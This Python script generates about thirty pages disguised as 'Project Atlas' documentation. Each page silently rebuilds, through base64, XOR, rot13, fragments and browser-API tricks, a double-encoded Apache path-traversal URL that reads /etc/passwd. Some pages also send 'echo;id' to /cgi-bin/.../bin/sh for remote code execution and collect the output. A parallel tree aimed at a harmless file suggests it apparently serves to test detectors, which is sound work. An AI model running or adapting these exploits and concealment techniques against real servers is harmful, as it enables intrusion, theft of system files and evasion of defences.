#!/usr/bin/env python3
# generate_pages.py — emits the Category 1 content-smuggling deliverer pages.
#
# Produces two trees, each 30 pages + fragments, identical in technique but
# differing only in the leak target:
#   pages/     TP — every page reconstructs the traversal to /etc/passwd (root:x:)
#   pages_fp/  FP — every page reconstructs the traversal to fptest.html (FPTEST)
#
# Each page is fully self-contained HTML+JS. Nav pages (T1-T4) rebuild the
# traversal URL client-side and trigger a JS navigation to the victim; recon
# pages (T5) fire the real RCE then fetch wrap.cgi on the victim and rebuild
# the wrapped output into a #recon-done element. Both trees are served either
# from the attacker deliverer (:8090) or copied into Apache htdocs (same-origin).
import os

OUT = os.path.join(os.path.dirname(os.path.abspath(__file__)), "pages")

LEAK_PATH = "/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"
FP_PATH = ("/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65"
           "/usr/local/apache2/htdocs/fptest.html")
VICTIM = "http://localhost:8080"

# ---------------------------------------------------------------------------
# benign-looking filler content shared by every page
# ---------------------------------------------------------------------------
BENIGN_TITLE = "Project Atlas — Documentation"

BENIGN_BODY = """
<h1>Project Atlas — Documentation</h1>
<p>This page is part of the internal documentation site for Project Atlas, the
team's knowledge base for service reliability and incident response. The content
you see here is rendered from our static documentation pipeline and does not
contain any executable logic beyond the standard navigation helpers.</p>
<h2>Service Overview</h2>
<p>The platform consists of a small set of long-running services that are
discovered through a shared registry. Each service exposes a health endpoint and
publishes structured telemetry that the on-call team uses to triage alerts.</p>
<h2>Runbook</h2>
<p>When a service degrades, the operator should first confirm the deployment
state, then inspect the recent change log for the affected component, and only
then escalate to the owning team. Rely on the documented checklists rather than
ad-hoc commands.</p>
"""

WRAP_TYPES = {
    "txt":  ("html_reconstructs_txt_output",   "text"),
    "zip":  ("html_reconstructs_zip_output",   "zip"),
    "rar":  ("html_reconstructs_rar_output",   "rar"),
    "rtf":  ("html_reconstructs_doc_rtf_output", "rtf"),
    "js":   ("html_reconstructs_js_cmd_output", "js"),
    "mime": ("mime_mismatch_smuggled_output",  "mime"),
}

# shared client-side wrapper extractor for T5 recon pages
RECON_JS = r"""
var RECON = (function () {
    var START = "__P4YLOAD_START__";
    var END = "__P4YLOAD_END__";
    function unescapeRtf(s) {
        return s.replace(/\\par\s*/g, "\n")
                .replace(/\\\{/g, "{").replace(/\\\}/g, "}")
                .replace(/\\\\/g, "\\").replace(/\\b0/g, "");
    }
    function unescapeJs(s) {
        return s.replace(/\\"/g, '"').replace(/\\\\/g, "\\");
    }
    return function (type, text) {
        var a = text.indexOf(START), b = text.indexOf(END);
        var body = (a >= 0 && b > a) ? text.slice(a + START.length, b) : text;
        switch (type) {
            case "rtf": return unescapeRtf(body);
            case "js":  return unescapeJs(body);
            default:    return body;
        }
    };
})();
"""

def esc(s):
    return s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")


def base64(s):
    import base64 as b64
    return b64.b64encode(s.encode()).decode()


def hexify(s):
    return "".join("\\x%02x" % ord(c) for c in s)


def hexarray(s):
    return "[" + ",".join("0x%02x" % ord(c) for c in s) + "]"


def urlquote(s):
    from urllib.parse import quote
    return quote(s, safe="")


def page_shell(title, benign_body, hidden_html, script, recon=False):
    done = ""
    if recon:
        done = '<div id="recon-done" data-done="0" style="display:none"></div>'
    return (
        "<!DOCTYPE html>\n<html>\n<head>\n<meta charset=\"utf-8\">\n"
        "<title>%s</title>\n<style>body{font-family:sans-serif;max-width:60em;"
        "margin:2em auto;color:#222}code{background:#f4f4f4}</style>\n</head>\n"
        "<body>\n%s\n%s\n%s<script>\n%s\n</script>\n</body>\n</html>\n"
        % (esc(title), benign_body, hidden_html, done, script)
    )


def nav_script(build_code):
    return (
        "function go(){var t=%s;window.location.href=t;}\n"
        "window.addEventListener('DOMContentLoaded',go);\n" % build_code
    )


# ---------------------------------------------------------------------------
# T1 — Delivery of Benign-Looking HTML Content
# ---------------------------------------------------------------------------
def t1_pages(url):
    pages = {}
    hidden_base64 = base64(url)

    pages["plain_benign_html_page"] = page_shell(
        "Project Atlas — Documentation",
        BENIGN_BODY,
        '<p id="nav-target" class="sr-only" hidden>%s</p>' % esc(url),
        nav_script("document.getElementById('nav-target').textContent.trim()"),
    )

    pages["hidden_base64_text_blob"] = page_shell(
        "Project Atlas — Documentation",
        BENIGN_BODY,
        '<script type="text/plain" id="blob">%s</script>' % hidden_base64,
        nav_script("atob(document.getElementById('blob').textContent.trim())"),
    )

    pages["javascript_blob_reconstruction"] = page_shell(
        "Project Atlas — Documentation",
        BENIGN_BODY,
        "",
        "var _parts=['%s','%s','%s','%s'];\n"
        "function go(){var b=new Blob(_parts,{type:'text/plain'});"
        "var r=new FileReader();r.onload=function(){"
        "window.location.href=r.result;};r.readAsText(b);}\n"
        "window.addEventListener('DOMContentLoaded',go);\n"
        % (url[:40], url[40:80], url[80:120], url[120:]) ,
    )

    pages["delayed_reconstruction_trigger"] = page_shell(
        "Project Atlas — Documentation",
        BENIGN_BODY,
        '<span id="d" hidden>%s</span>' % esc(url),
        "var _t=document.getElementById('d').textContent.trim();\n"
        "function go(){window.location.href=_t;}\n"
        "window.addEventListener('DOMContentLoaded',function(){"
        "setTimeout(go,3000);});\n",
    )

    pages["split_payload_chunks"] = page_shell(
        "Project Atlas — Documentation",
        BENIGN_BODY,
        '<span class="c1" hidden>%s</span><span class="c2" hidden>%s</span>'
        '<span class="c3" hidden>%s</span>' % (esc(url[:50]), esc(url[50:110]), esc(url[110:])),
        "var c=function(n){return document.querySelector('.c'+n).textContent};\n"
        "function go(){window.location.href=c(1)+c(2)+c(3);}\n"
        "window.addEventListener('DOMContentLoaded',go);\n",
    )

    pages["benign_mime_html_reconstruction"] = page_shell(
        "Project Atlas — Documentation",
        BENIGN_BODY,
        '<img src="assets/%s" alt="chart" width="0" height="0" hidden>'
        '<script id="p" src="assets/%s"></script>'
        % (base64(url), base64(url)),
        "var _s=null;\n"
        "function go(){\n"
        "fetch('assets/%s').then(function(r){return r.text()}).then(function(t){"
        "window.location.href=atob(t.trim());}).catch(function(e){"
        "console.log(e);});}\n"
        "window.addEventListener('DOMContentLoaded',go);\n" % base64(url),
    )
    return pages


# ---------------------------------------------------------------------------
# T1 (extended) — more benign-looking containers
# ---------------------------------------------------------------------------
def t1_extra_pages(url):
    pages = {}
    b = base64(url)

    pages["smug_html_comment"] = page_shell(
        "Project Atlas — Documentation",
        BENIGN_BODY,
        '<!-- data-payload="%s" -->' % b,
        "function go(){var src=document.documentElement.outerHTML;"
        "var m=src.match(/<!--\\s*data-payload=\"([^\"]+)\"\\s*-->/);"
        "window.location.href=m?atob(m[1]):'/';}\n"
        "window.addEventListener('DOMContentLoaded',go);\n",
    )

    # each char of the URL emitted as an HTML numeric entity; the DOM parser
    # decodes them back, so the wire bytes are pure &#[0-9]; sequences
    entities = "".join("&#%d;" % ord(c) for c in url)
    pages["smug_html_entity"] = page_shell(
        "Project Atlas — Documentation",
        BENIGN_BODY,
        '<span id="e" hidden>%s</span>' % entities,
        "function go(){window.location.href="
        "document.getElementById('e').textContent;}\n"
        "window.addEventListener('DOMContentLoaded',go);\n",
    )

    # payload in a CSS custom property; read back via getComputedStyle
    pages["smug_html_css"] = page_shell(
        "Project Atlas — Documentation",
        BENIGN_BODY,
        '<style>:root{--payload:"%s"}</style>\n<div id="s" hidden></div>' % b,
        "function go(){var v=getComputedStyle(document.getElementById('s'))"
        ".getPropertyValue('--payload').trim().replace(/\"/g,'');"
        "window.location.href=atob(v);}\n"
        "window.addEventListener('DOMContentLoaded',go);\n",
    )
    return pages


# ---------------------------------------------------------------------------
# T2 — Encoded Payload Embedding (Data Without Semantics)
# ---------------------------------------------------------------------------
def t2_pages(url):
    pages = {}
    b = base64(url)
    hexs = hexarray(url)
    uq = urlquote(url)
    half = len(b) // 2

    pages["base64_payload_javascript_string"] = page_shell(
        "Project Atlas — Documentation",
        BENIGN_BODY,
        "",
        "var _enc='%s';\nfunction go(){window.location.href=atob(_enc);}\n"
        "window.addEventListener('DOMContentLoaded',go);\n" % b,
    )

    pages["hex_encoded_payload_array"] = page_shell(
        "Project Atlas — Documentation",
        BENIGN_BODY,
        "",
        "var _hex=%s;\nfunction go(){var s='';for(var i=0;i<_hex.length;i++)"
        "s+=String.fromCharCode(_hex[i]);window.location.href=s;}\n"
        "window.addEventListener('DOMContentLoaded',go);\n" % hexs,
    )

    pages["url_encoded_payload_string"] = page_shell(
        "Project Atlas — Documentation",
        BENIGN_BODY,
        "",
        "var _enc='%s';\nfunction go(){window.location.href=decodeURIComponent(_enc);}\n"
        "window.addEventListener('DOMContentLoaded',go);\n" % uq,
    )

    pages["split_encoded_chunks"] = page_shell(
        "Project Atlas — Documentation",
        BENIGN_BODY,
        "",
        "var _a='%s';\nvar _b='%s';\nfunction go(){"
        "window.location.href=atob(_a+_b);}\n"
        "window.addEventListener('DOMContentLoaded',go);\n" % (b[:half], b[half:]),
    )

    # chunks stored out of order + reversed; rebuild by index then reverse
    ch = []
    n = 4
    per = len(b) // n
    for i in range(n):
        ch.append(b[i * per:(i + 1) * per])
    ch.reverse()
    arr = "[" + ",".join('"%s"' % c for c in ch) + "]"
    pages["reversed_reordered_encoded_chunks"] = page_shell(
        "Project Atlas — Documentation",
        BENIGN_BODY,
        "",
        "var _ch=%s;\nfunction go(){var s='';"
        "for(var i=0;i<_ch.length;i++)s+=_ch[_ch.length-1-i];"
        "window.location.href=atob(s);}\n"
        "window.addEventListener('DOMContentLoaded',go);\n" % arr,
    )

    pages["encoded_payload_data_attribute_comment"] = page_shell(
        "Project Atlas — Documentation",
        BENIGN_BODY,
        '<!-- data-payload="%s" -->\n<div id="dp" data-payload="%s"></div>'
        % (b, b),
        "function go(){var t=document.getElementById('dp').getAttribute('data-payload');"
        "window.location.href=atob(t);}\n"
        "window.addEventListener('DOMContentLoaded',go);\n",
    )
    return pages


# ---------------------------------------------------------------------------
# T2 (extended) — additional encodings
# ---------------------------------------------------------------------------
def rot13(s):
    out = []
    for c in s:
        if "a" <= c <= "z":
            out.append(chr((ord(c) - ord("a") + 13) % 26 + ord("a")))
        elif "A" <= c <= "Z":
            out.append(chr((ord(c) - ord("A") + 13) % 26 + ord("A")))
        else:
            out.append(c)
    return "".join(out)


def t2_extra_pages(url):
    pages = {}
    b = base64(url)

    # rot13 of base64: only A-Za-z rotate, digits/+/=/stay put — so the wire
    # carries a string that is not decodable base64 until un-rotated
    pages["enc_rot13"] = page_shell(
        "Project Atlas — Documentation",
        BENIGN_BODY,
        "",
        "var _enc='%s';\n"
        "function r13(s){var o='';for(var i=0;i<s.length;i++){var c=s[i];"
        "if(/[a-z]/.test(c))o+=String.fromCharCode((c.charCodeAt(0)-97+13)%%26+97);"
        "else if(/[A-Z]/.test(c))o+=String.fromCharCode((c.charCodeAt(0)-65+13)%%26+65);"
        "else o+=c;}return o;}\n"
        "function go(){window.location.href=atob(r13(_enc));}\n"
        "window.addEventListener('DOMContentLoaded',go);\n" % rot13(b),
    )

    # XOR with a single byte key; the wire carries a byte array whose values
    # are not ASCII, not base64, and not URL — pure opaque numeric data
    key = 0x2A
    xored = [ord(c) ^ key for c in b]
    pages["enc_xor"] = page_shell(
        "Project Atlas — Documentation",
        BENIGN_BODY,
        "",
        "var _k=0x2A;\nvar _x=%s;\n"
        "function go(){var s='';for(var i=0;i<_x.length;i++)"
        "s+=String.fromCharCode(_x[i]^_k);window.location.href=atob(s);}\n"
        "window.addEventListener('DOMContentLoaded',go);\n"
        % ("[" + ",".join(str(v) for v in xored) + "]"),
    )

    # UTF-16: each char of the URL encoded as \uXXXX escapes — the wire is a
    # valid JS string literal where the target is unreadable without decode
    utf16 = "".join("\\u%04x" % ord(c) for c in url)
    pages["enc_utf16"] = page_shell(
        "Project Atlas — Documentation",
        BENIGN_BODY,
        "",
        "var _s='%s';\nfunction go(){window.location.href=_s;}\n"
        "window.addEventListener('DOMContentLoaded',go);\n" % utf16,
    )
    return pages


# ---------------------------------------------------------------------------
# T3 — Client-Side Reconstruction via Browser APIs
# ---------------------------------------------------------------------------
def t3_pages(url):
    pages = {}
    b = base64(url)
    codes = hexarray(url)

    pages["blob_api_reconstruction"] = page_shell(
        "Project Atlas — Documentation",
        BENIGN_BODY,
        "",
        "var _enc='%s';\nfunction go(){"
        "var blob=new Blob([atob(_enc)],{type:'text/plain'});"
        "var r=new FileReader();r.onload=function(){window.location.href=r.result;};"
        "r.readAsText(blob);}\nwindow.addEventListener('DOMContentLoaded',go);\n" % b,
    )

    pages["arraybuffer_uint8array_reconstruction"] = page_shell(
        "Project Atlas — Documentation",
        BENIGN_BODY,
        "",
        "var _bytes=%s;\nfunction go(){"
        "var buf=new ArrayBuffer(_bytes.length);var v=new Uint8Array(buf);"
        "for(var i=0;i<_bytes.length;i++)v[i]=_bytes[i];"
        "var s=new TextDecoder().decode(v);window.location.href=s;}\n"
        "window.addEventListener('DOMContentLoaded',go);\n" % codes,
    )

    pages["data_uri_download"] = page_shell(
        "Project Atlas — Documentation",
        BENIGN_BODY,
        "",
        "var _enc='%s';\nfunction go(){"
        "var u='data:text/plain;base64,'+_enc;"
        "fetch(u).then(function(r){return r.text()}).then(function(t){"
        "window.location.href=t;});}\nwindow.addEventListener('DOMContentLoaded',go);\n" % b,
    )

    pages["canvas_api_assisted_reconstruction"] = page_shell(
        "Project Atlas — Documentation",
        BENIGN_BODY,
        '<canvas id="px" width="1" height="128" hidden></canvas>',
        "var _bytes=%s;\nfunction go(){"
        "var cv=document.getElementById('px');var cx=cv.getContext('2d');"
        "var img=cx.createImageData(1,128);"
        "for(var i=0;i<_bytes.length;i++){"
        "img.data[i*4]=_bytes[i];img.data[i*4+1]=0;img.data[i*4+2]=0;"
        "img.data[i*4+3]=255;}"
        "cx.putImageData(img,0,0);"
        "var out=cx.getImageData(0,0,1,128).data;var s='';"
        "for(var j=0;j<_bytes.length;j++)s+=String.fromCharCode(out[j*4]);"
        "window.location.href=s;}\nwindow.addEventListener('DOMContentLoaded',go);\n" % codes,
    )

    pages["web_worker_reconstruction"] = page_shell(
        "Project Atlas — Documentation",
        BENIGN_BODY,
        "",
        "var _enc='%s';\nfunction go(){"
        "var w=new Worker(URL.createObjectURL(new Blob(["
        "'self.onmessage=function(e){postMessage(atob(e.data));}'"
        "],{type:'application/javascript'})));"
        "w.onmessage=function(e){window.location.href=e.data;};"
        "w.postMessage(_enc);}\nwindow.addEventListener('DOMContentLoaded',go);\n" % b,
    )

    pages["indexeddb_localstorage_staged_reconstruction"] = page_shell(
        "Project Atlas — Documentation",
        BENIGN_BODY,
        "",
        "var _a='%s';\nvar _b='%s';\n"
        "function stage(){try{localStorage.setItem('s1',_a);"
        "localStorage.setItem('s2',_b);}catch(e){}"
        "setTimeout(assemble,500);}\n"
        "function assemble(){var t=localStorage.getItem('s1')+localStorage.getItem('s2');"
        "window.location.href=atob(t);}\n"
        "window.addEventListener('DOMContentLoaded',stage);\n" % (b[:len(b)//2], b[len(b)//2:]),
    )
    return pages


# ---------------------------------------------------------------------------
# T3 (extended) — fromCharCode reconstruction
# ---------------------------------------------------------------------------
def t3_extra_pages(url):
    pages = {}
    codes = [ord(c) for c in url]
    arr = "[" + ",".join(str(v) for v in codes) + "]"

    # the wire is a list of decimal char codes; String.fromCharCode rebuilds
    # the target — no string form of the URL ever appears on the wire
    pages["api_fromcharcode"] = page_shell(
        "Project Atlas — Documentation",
        BENIGN_BODY,
        "",
        "var _c=%s;\nfunction go(){var s='';"
        "for(var i=0;i<_c.length;i++)s+=String.fromCharCode(_c[i]);"
        "window.location.href=s;}\n"
        "window.addEventListener('DOMContentLoaded',go);\n" % arr,
    )
    return pages


# ---------------------------------------------------------------------------
# T4 — Fragmented Payload Delivery (Semantic Diffusion)
# ---------------------------------------------------------------------------
def t4_pages(url, subdir):
    pages = {}
    frags = {}
    b = base64(url)
    n = 4
    per = len(b) // n
    parts = [b[i * per:(i + 1) * per] for i in range(n)]
    parts[-1] = b[per * (n - 1):]

    # payload_split_script_variables — chunks across separate <script> blocks
    blocks = "\n".join(
        '<script>var _v%d="%s";</script>' % (i, parts[i]) for i in range(n)
    )
    pages["payload_split_script_variables"] = page_shell(
        "Project Atlas — Documentation",
        BENIGN_BODY,
        blocks,
        "function go(){var s='';for(var i=0;i<%d;i++)"
        "s+=eval('_v'+i);window.location.href=atob(s);}\n"
        "window.addEventListener('DOMContentLoaded',go);\n" % n,
    )

    # payload_split_html_elements — chunks across html element text nodes
    els = "\n".join('<li class="item" data-idx="%d" hidden>%s</li>' % (i, esc(parts[i])) for i in range(n))
    pages["payload_split_html_elements"] = page_shell(
        "Project Atlas — Documentation",
        BENIGN_BODY,
        "<ul id=\"parts\">\n%s\n</ul>" % els,
        "function go(){var items=document.querySelectorAll('#parts .item');"
        "var s='';for(var i=0;i<items.length;i++)s+=items[i].textContent;"
        "window.location.href=atob(s);}\nwindow.addEventListener('DOMContentLoaded',go);\n",
    )

    # payload_split_multiple_http_responses — one fragment per HTTP response
    frags["payload_split_multiple_http_responses"] = parts
    pages["payload_split_multiple_http_responses"] = page_shell(
        "Project Atlas — Documentation",
        BENIGN_BODY,
        "",
        "var _n=%d;\nfunction go(){var _rec={};var _got=0;"
        "for(var i=0;i<_n;i++){(function(i){"
        "fetch('frag/payload_split_multiple_http_responses/'+i)"
        ".then(function(r){return r.text()}).then(function(t){"
        "_rec[i]=t;if(++_got===_n){var s='';for(var j=0;j<_n;j++)s+=_rec[j];"
        "window.location.href=atob(s);}});})(i);}}\n"
        "window.addEventListener('DOMContentLoaded',go);\n" % n,
    )

    # interleaved_benign_malicious_chunks — malicious chunks tagged, benign filler between
    mixed = ["BM:" + parts[0], "TEXT:lorem ipsum dolor sit amet consectetur adipiscing",
             "BM:" + parts[1], "TEXT:sed do eiusmod tempor incididunt ut labore",
             "BM:" + parts[2], "TEXT:et dolore magna aliqua ut enim ad minim",
             "BM:" + parts[3], "TEXT:veniam quis nostrud exercitation ullamco"]
    pages["interleaved_benign_malicious_chunks"] = page_shell(
        "Project Atlas — Documentation",
        BENIGN_BODY,
        "",
        ("var _mixed=%s;\nfunction go(){var s='';"
         "for(var i=0;i<_mixed.length;i++){if(_mixed[i].indexOf('BM:')===0)"
         "s+=_mixed[i].slice(3);}window.location.href=atob(s);}\n"
         "window.addEventListener('DOMContentLoaded',go);\n"
         % ("[" + ",".join('"%s"' % c for c in mixed) + "]")),
    )

    # out_of_order_chunk_delivery — fragments fetched shuffled, tagged by index
    order = [2, 0, 3, 1]
    frags["out_of_order_chunk_delivery"] = [parts[i] for i in range(n)]
    pages["out_of_order_chunk_delivery"] = page_shell(
        "Project Atlas — Documentation",
        BENIGN_BODY,
        "",
        "var _order=%s;\nvar _rec={};var _got=0;var _n=%d;\n"
        "function go(){_order.forEach(function(i){"
        "fetch('frag/out_of_order_chunk_delivery/'+i)"
        ".then(function(r){return r.text()}).then(function(t){"
        "_rec[i]=t;if(++_got===_n){var s='';for(var j=0;j<_n;j++)s+=_rec[j];"
        "window.location.href=atob(s);}});});}\n"
        "window.addEventListener('DOMContentLoaded',go);\n"
        % ("[" + ",".join(str(i) for i in order) + "]", n),
    )

    # delayed_chunk_reconstruction — fragments arrive with staggered delays
    frags["delayed_chunk_reconstruction"] = parts
    delays = [0, 500, 1200, 1800]
    pages["delayed_chunk_reconstruction"] = page_shell(
        "Project Atlas — Documentation",
        BENIGN_BODY,
        "",
        "var _d=%s;var _rec={};var _got=0;var _n=%d;\n"
        "function go(){for(var i=0;i<_n;i++){(function(i){"
        "setTimeout(function(){fetch('frag/delayed_chunk_reconstruction/'+i)"
        ".then(function(r){return r.text()}).then(function(t){"
        "_rec[i]=t;if(++_got===_n){var s='';for(var j=0;j<_n;j++)s+=_rec[j];"
        "window.location.href=atob(s);}});},_d[i]);})(i);}}\n"
        "window.addEventListener('DOMContentLoaded',go);\n"
        % ("[" + ",".join(str(d) for d in delays) + "]", n),
    )
    return pages, frags


# ---------------------------------------------------------------------------
# T4 (extended) — variable fragment counts over multiple HTTP responses
# ---------------------------------------------------------------------------
def t4_extra_pages(url, subdir):
    pages = {}
    frags = {}
    b = base64(url)
    for n in (2, 3, 5):
        name = "frag_%d" % n
        per = len(b) // n
        parts = [b[i * per:(i + 1) * per] for i in range(n)]
        parts[-1] = b[per * (n - 1):]
        frags[name] = parts
        pages[name] = page_shell(
            "Project Atlas — Documentation",
            BENIGN_BODY,
            "",
            "var _n=%d;\nfunction go(){var _rec={};var _got=0;"
            "for(var i=0;i<_n;i++){(function(i){"
            "fetch('frag/%s/'+i)"
            ".then(function(r){return r.text()}).then(function(t){"
            "_rec[i]=t;if(++_got===_n){var s='';for(var j=0;j<_n;j++)s+=_rec[j];"
            "window.location.href=atob(s);}});})(i);}}\n"
            "window.addEventListener('DOMContentLoaded',go);\n" % (n, name),
        )
    return pages, frags


# ---------------------------------------------------------------------------
# T5 — Use of Legitimate File Types for Smuggled Output (recon pages)
# ---------------------------------------------------------------------------
def t5_pages(benign):
    pages = {}
    rce_body = "echo;id"
    rce_url = VICTIM + "/cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh"
    benign_q = "&benign=1" if benign else ""

    for wrap, (name, type_) in WRAP_TYPES.items():
        pages[name] = page_shell(
            "Project Atlas — Documentation",
            BENIGN_BODY,
            "",
            RECON_JS + (
                "var _rce='%s';\nvar _wrap='%s';\n"
                "function go(){\n"
                "fetch(_rce,{method:'POST',mode:'no-cors',body:'%s'}).catch(function(){});\n"
                "fetch(_wrap).then(function(r){return r.text()}).then(function(t){\n"
                "var out=RECON('%s',t);\n"
                "var el=document.getElementById('recon-done');\n"
                "el.textContent=out;el.setAttribute('data-done','1');\n"
                "}).catch(function(e){var el=document.getElementById('recon-done');"
                "el.textContent='ERR '+e;el.setAttribute('data-done','1');});\n}\n"
                "window.addEventListener('DOMContentLoaded',go);\n"
                % (rce_url, VICTIM + "/cgi-bin/wrap.cgi?type=%s%s" % (type_, benign_q),
                   rce_body, type_)
            ),
            recon=True,
        )
    return pages


# ---------------------------------------------------------------------------
# T5 (extended) — blob-wrapped legitimate output types
# ---------------------------------------------------------------------------
def t5_extra_pages(benign):
    pages = {}
    rce_body = "echo;id"
    rce_url = VICTIM + "/cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh"
    benign_q = "&benign=1" if benign else ""

    # out_png_blob: RCE, then fetch wrap.cgi?type=mime and treat the bytes as a
    # legitimate PNG Blob (image/png). The body is a deliberate mime mismatch, so
    # the image does not need to decode — the payload is extracted from the blob
    # text between the markers, proving the browser accepted an image/* wrapper.
    pages["out_png_blob"] = page_shell(
        "Project Atlas — Documentation",
        BENIGN_BODY,
        '<img id="img" hidden>',
        RECON_JS + (
            "var _rce='%s';\nvar _wrap='%s';\n"
            "function go(){\n"
            "fetch(_rce,{method:'POST',mode:'no-cors',body:'%s'}).catch(function(){});\n"
            "fetch(_wrap).then(function(r){return r.blob()}).then(function(blob){\n"
            "var u=URL.createObjectURL(blob);document.getElementById('img').src=u;\n"
            "return blob.text().then(function(t){\n"
            "var out=RECON('txt',t);\n"
            "var el=document.getElementById('recon-done');\n"
            "el.textContent=out;el.setAttribute('data-done','1');\n});\n"
            "}).catch(function(e){var el=document.getElementById('recon-done');"
            "el.textContent='ERR '+e;el.setAttribute('data-done','1');});\n}\n"
            "window.addEventListener('DOMContentLoaded',go);\n"
            % (rce_url, VICTIM + "/cgi-bin/wrap.cgi?type=mime%s" % benign_q, rce_body)
        ),
        recon=True,
    )

    # out_pdf_blob: RCE, then fetch wrap.cgi?type=pdf and hand the bytes to a
    # <embed> as application/pdf (proving it is a parseable PDF container) while
    # extracting the payload from the stream text.
    pages["out_pdf_blob"] = page_shell(
        "Project Atlas — Documentation",
        BENIGN_BODY,
        '<embed id="pdf" type="application/pdf" hidden>',
        RECON_JS + (
            "var _rce='%s';\nvar _wrap='%s';\n"
            "function go(){\n"
            "fetch(_rce,{method:'POST',mode:'no-cors',body:'%s'}).catch(function(){});\n"
            "fetch(_wrap).then(function(r){return r.blob()}).then(function(blob){\n"
            "var u=URL.createObjectURL(blob);var e=document.getElementById('pdf');\n"
            "e.src=u;\n"
            "return blob.text().then(function(t){\n"
            "var out=RECON('txt',t);\n"
            "var el=document.getElementById('recon-done');\n"
            "el.textContent=out;el.setAttribute('data-done','1');\n});\n"
            "}).catch(function(e){var el=document.getElementById('recon-done');"
            "el.textContent='ERR '+e;el.setAttribute('data-done','1');});\n}\n"
            "window.addEventListener('DOMContentLoaded',go);\n"
            % (rce_url, VICTIM + "/cgi-bin/wrap.cgi?type=pdf%s" % benign_q, rce_body)
        ),
        recon=True,
    )
    return pages


# ---------------------------------------------------------------------------
def main():
    import shutil
    if os.path.exists(OUT):
        shutil.rmtree(OUT)
    for sub in ("", "fp"):
        pass

    def emit(tree, name, html):
        d = os.path.join(OUT, tree)
        os.makedirs(d, exist_ok=True)
        with open(os.path.join(d, name + ".html"), "w") as f:
            f.write(html)

    def emit_frags(tree, fragmap):
        for case, parts in fragmap.items():
            d = os.path.join(OUT, tree, "frag", case)
            os.makedirs(d, exist_ok=True)
            for i, p in enumerate(parts):
                with open(os.path.join(d, str(i)), "w") as f:
                    f.write(p)

    def emit_assets(tree, url):
        d = os.path.join(OUT, tree, "assets")
        os.makedirs(d, exist_ok=True)
        with open(os.path.join(d, base64(url)), "w") as f:
            f.write(base64(url))

    for tree, url in (("", LEAK_PATH), ("fp", FP_PATH)):
        full = VICTIM + url
        for pages in (t1_pages(full), t1_extra_pages(full),
                      t2_pages(full), t2_extra_pages(full),
                      t3_pages(full), t3_extra_pages(full)):
            for name, html in pages.items():
                emit(tree, name, html)
        t4p, frags = t4_pages(full, tree)
        for name, html in t4p.items():
            emit(tree, name, html)
        t4x, fragsx = t4_extra_pages(full, tree)
        for name, html in t4x.items():
            emit(tree, name, html)
        frags.update(fragsx)
        emit_frags(tree, frags)
        emit_assets(tree, full)
        for name, html in t5_pages(benign=(tree == "fp")).items():
            emit(tree, name, html)
        for name, html in t5_extra_pages(benign=(tree == "fp")).items():
            emit(tree, name, html)

    print("generated pages under %s" % OUT)
    for tree in ("", "fp"):
        d = os.path.join(OUT, tree)
        n = len([f for f in os.listdir(d) if f.endswith(".html")])
        print("  %-3s -> %d html pages" % (tree or "tp", n))


if __name__ == "__main__":
    main()